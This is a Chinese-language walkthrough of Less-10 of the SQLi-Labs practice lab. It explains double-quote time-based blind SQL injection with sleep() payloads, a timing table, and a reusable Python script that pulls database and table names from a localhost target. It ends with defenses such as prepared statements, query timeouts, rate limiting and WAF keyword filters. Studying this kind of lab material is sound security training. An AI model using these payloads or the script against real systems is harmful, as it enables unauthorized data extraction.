# SQLi-Labs Less-10 双引号时间盲注 通关笔记

> **L10 = L9 换了引号。**
>
> 闭合从 `'` 变成 `"`，其他一模一样。
>
> 难点在于：**连判断闭合都只能靠时间。**

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-10 (Blind - Time Based - Double Quotes) |
| 地址 | `http://localhost/sqli-labs/Less-10/` |
| 参数 | `id`（GET） |
| 类型 | 字符型（双引号）+ 无回显 + 无报错 + 页面无差异 |
| 目标 | 靠响应时间问出数据 |

---

## 二、和 L9 的唯一区别

### 2.1 源码

**L9：**

```php
$sql="SELECT * FROM users WHERE id='$id' LIMIT 0,1";
```

**L10：**

```php
$id = '"'.$id.'"';
$sql="SELECT * FROM users WHERE id=$id LIMIT 0,1";
```

**等价于：**

```sql
SELECT * FROM users WHERE id="$id" LIMIT 0,1
```

### 2.2 页面输出（两关完全一样）

```php
if($row){
    echo 'You are in...........';    // 第 37 行
}else{
    echo 'You are in...........';    // 第 45 行
}
```

**不管成功失败，都是同一句话。**

### 2.3 差异表

| | L9 | **L10** |
| --- | --- | --- |
| 闭合 | `'` | **`"`** |
| 页面 | `You are in` | `You are in` |
| 报错 | 不显示 | 不显示 |
| 信号 | 响应时间 | 响应时间 |
| 方法 | 时间盲注 | 时间盲注 |

**只有闭合符不同。**

---

## 三、实测数据（关键对比）

| payload | 响应时间 | 判断 |
| --- | --- | --- |
| `?id=1` | 0.04s | 正常 |
| `?id=1'` | 0.02s | 无延迟 |
| `?id=1"` | 0.01s | 无延迟 |
| **`?id=1" and sleep(2) -- `** | **2.03s** | ✅ **闭合对了** |
| **`?id=1' and sleep(2) -- `** | **0.03s** | ❌ 单引号不对，sleep 没执行 |
| `?id=1" and if(1=1,sleep(2),0) -- ` | **2.03s** | ✅ 条件为真 |
| `?id=1" and if(1=2,sleep(2),0) -- ` | 0.01s | ✅ 条件为假 |
| `?id=1" and if(length(database())=8,sleep(2),0) -- ` | **2.03s** | ✅ 库名长度 8 |

**这张表就是整关的核心：**

```
带 " 的 sleep  →  慢
带 ' 的 sleep  →  快
```

**一慢一快，就知道该用哪个引号。**

---

## 四、我的操作步骤

### 步骤 1：打开

```
http://localhost/sqli-labs/Less-10/?id=1
```

页面：`You are in...........`

### 步骤 2：试单引号

```
?id=1' and sleep(2) --+
```

**秒出（0.03s）→ 单引号不是边界。**

### 步骤 3：试双引号

```
?id=1" and sleep(2) --+
```

**卡 2 秒 → 闭合成功。**

### 步骤 4：确认盲注

```
?id=1" and if(1=1,sleep(2),0) --+     →  卡 2 秒
?id=1" and if(1=2,sleep(2),0) --+     →  秒出
```

### 步骤 5：问库名长度

```
?id=1" and if(length(database())=8,sleep(2),0) --+   →  卡 2 秒（真）
?id=1" and if(length(database())=9,sleep(2),0) --+   →  秒出（假）
```

### 步骤 6：问每一位

```
?id=1" and if(ascii(substr(database(),1,1))=115,sleep(2),0) --+
?id=1" and if(ascii(substr(database(),2,1))=101,sleep(2),0) --+
```

---

## 五、原理分析

### 5.1 闭合判断：唯一的办法是"计时"

**L10 的页面永远是 `You are in`，所以：**

| 想看 | 看不到 |
| --- | --- |
| 语法对不对 | ❌ 页面一样 |
| 有没有数据 | ❌ 页面一样 |
| 报错信息 | ❌ 不显示 |

**只能这样测：**

```sql
?id=1' and sleep(2) --+     →  快  →  单引号不成立
?id=1" and sleep(2) --+     →  慢  →  双引号成立
```

**哪一次变慢，哪一次就是对的。**

### 5.2 为什么 `'` 不生效

```sql
-- 输入 1'
WHERE id="1'"
         └─┬─┘
      完整字符串 "1'"
```

**单引号落在双引号内部，只是普通字符。**

**后面的 `and sleep(2)` 也就变成了字符串的一部分，不会执行。**

### 5.3 时间盲注的三件套

```sql
if( 条件 , sleep(2) , 0 )
```

| 部分 | 作用 |
| --- | --- |
| `条件` | 你的问题（长度对不对、字符是不是它） |
| `sleep(2)` | 真的时候睡 2 秒 |
| `0` | 假的时候立刻返回 |

**把"真假"翻译成"快慢"。**

---

## 六、脚本（直接复用 L9 的）

**只改两处：**

```python
import urllib.request, urllib.parse, time

BASE = "http://localhost/sqli-labs/Less-10/"   # ① 改地址
DELAY = 2

def check(cond):
    # ② 单引号换成双引号
    payload = '1" and if(' + cond + f',sleep({DELAY}),0) -- '
    url = BASE + "?id=" + urllib.parse.quote(payload)
    t0 = time.time()
    try:
        with urllib.request.urlopen(url, timeout=DELAY + 10) as r:
            r.read()
    except Exception:
        pass
    return (time.time() - t0) >= DELAY

def get_len(expr):
    lo, hi = 0, 300
    while lo < hi:
        mid = (lo + hi) // 2
        if check(f"length(({expr})) > {mid}"):
            lo = mid + 1
        else:
            hi = mid
    return lo

def get_char(expr, pos):
    lo, hi = 31, 127
    while lo < hi:
        mid = (lo + hi) // 2
        if check(f"ascii(substr(({expr}),{pos},1)) > {mid}"):
            lo = mid + 1
        else:
            hi = mid
    return chr(lo)

def dump(expr, label):
    n = get_len(expr)
    s = "".join(get_char(expr, i) for i in range(1, n + 1))
    print(f"{label} = {s}")

dump("select database()", "库名")
dump("select group_concat(table_name) from information_schema.tables "
     "where table_schema=database()", "表名")
```

**改两个地方，其他逻辑不用动。**

---

## 七、踩坑记录

### 坑 1：以为"页面没变 = 没注入"

**L10 的页面永远是 `You are in`。**

**必须用时间判断，不能看页面。**

### 坑 2：用 `and 1=1` / `and 1=2` 测

**这是 L8 的方法，在 L9/L10 完全看不出来。**

**必须用 `if(..., sleep(n), 0)`。**

### 坑 3：单引号测不出延迟就以为打不通

**试 `sleep` 时两种引号都要试：**

```
' and sleep(2)  →  快
" and sleep(2)  →  慢
```

**这次是双引号对，不代表下次也是。**

### 坑 4：sleep 秒数太小

**0.5 秒和网络抖动分不清。**

**建议 2~3 秒。**

### 坑 5：`--` 后的空格被编码坏

| 写法 | 有效 |
| --- | --- |
| `--+` | ✅ |
| `--%20` | ✅ |
| `--%2B` | ❌ |

**代码拼 URL 时容易踩。**

---

## 八、十关全面对比

### 8.1 一览表

| | L1 | L2 | L3 | L4 | L5 | L6 | L7 | L8 | L9 | **L10** |
| --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- |
| 闭合 | `'` | 无 | `')` | `")` | `'` | `"` | `'))` | `'` | `'` | **`"`** |
| 回显位 | 有 | 有 | 有 | 有 | 无 | 无 | 无 | 无 | 无 | **无** |
| 报错 | 有 | 有 | 有 | 有 | 有 | 有 | 有 | 无 | 无 | **无** |
| 页面差异 | 有 | 有 | 有 | 有 | 有 | 有 | 有 | 有 | 无 | **无** |

### 8.2 五组"双胞胎"

**前 10 关其实是 5 组，每组两个，只差引号：**

| 组 | 单引号版 | 双引号版 | 方法 |
| --- | --- | --- | --- |
| 1 | L1 | L4 | union |
| 2 | L3 | L4 | union + 括号 |
| 3 | L5 | L6 | 盲注 / 报错 |
| 4 | L8 | （无） | 布尔盲注 |
| 5 | **L9** | **L10** | **时间盲注** |

**看懂了单引号版，双引号版就是"抄一遍改引号"。**

### 8.3 一句话记十关

| 关卡 | 一句话 |
| --- | --- |
| L1 | 单引号，能看数据 |
| L2 | 没引号，能看数据 |
| L3 | 单引号 + 括号 |
| L4 | 双引号 + 括号 |
| L5 | 没回显，但有报错 |
| L6 | 没回显 + 双引号 |
| L7 | 写文件 |
| L8 | 只有"有字/没字" |
| L9 | 只有"快/慢" |
| **L10** | **只有"快/慢"，双引号版** |

---

## 九、防御怎么写

### 9.1 预编译（根本解）

```php
$stmt = $mysqli->prepare("SELECT * FROM users WHERE id=? LIMIT 0,1");
$stmt->bind_param('s', $id);
$stmt->execute();
```

**`sleep` 进不了 SQL 结构。**

### 9.2 查询超时

```sql
SET SESSION max_execution_time = 1000;   -- 1 秒
```

**`sleep(2)` 直接被掐断，时间盲注失效。**

### 9.3 限流 + 监控

| 手段 | 作用 |
| --- | --- |
| 频率限制 | 每分钟 ≤ N 次 |
| 慢请求告警 | 大量 2s+ 响应 = 可疑 |
| IP 封禁 | 高频即封 |

**时间盲注天然"慢且多"，特别容易被限流挡住。**

### 9.4 WAF

**拦 `sleep(`、`benchmark(`、`if(` 这些关键词。**

---

## 十、总结

### 本关要点

| 要点 | 内容 |
| --- | --- |
| 闭合 | `"` |
| 信号 | 只有响应时间 |
| 判断闭合 | `and sleep(2)` 比快慢 |
| 关键函数 | `if()` + `sleep()` |
| 和 L9 关系 | 只差一个引号 |

### 一句话

> **L10 就是 L9 的双引号版。**
>
> **页面什么都不告诉你，只能靠"数据库多想了 2 秒"来判断。**

### 一个实用技巧

**时间盲注里判断闭合，不用试报错，直接试 `sleep`：**

```sql
' and sleep(2)  →  快
" and sleep(2)  →  慢   ← 这个对
```

**一慢一快，答案就出来了。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
- [sqli-labs php7 兼容版](https://github.com/happygongzhuo/sqli-labs-php7)
- [OWASP: Blind SQL Injection](https://owasp.org/www-community/attacks/Blind_SQL_Injection)
- [MySQL: IF](https://dev.mysql.com/doc/refman/8.0/en/flow-control-functions.html)
- [MySQL: SLEEP](https://dev.mysql.com/doc/refman/8.0/en/miscellaneous-functions.html#function_sleep)
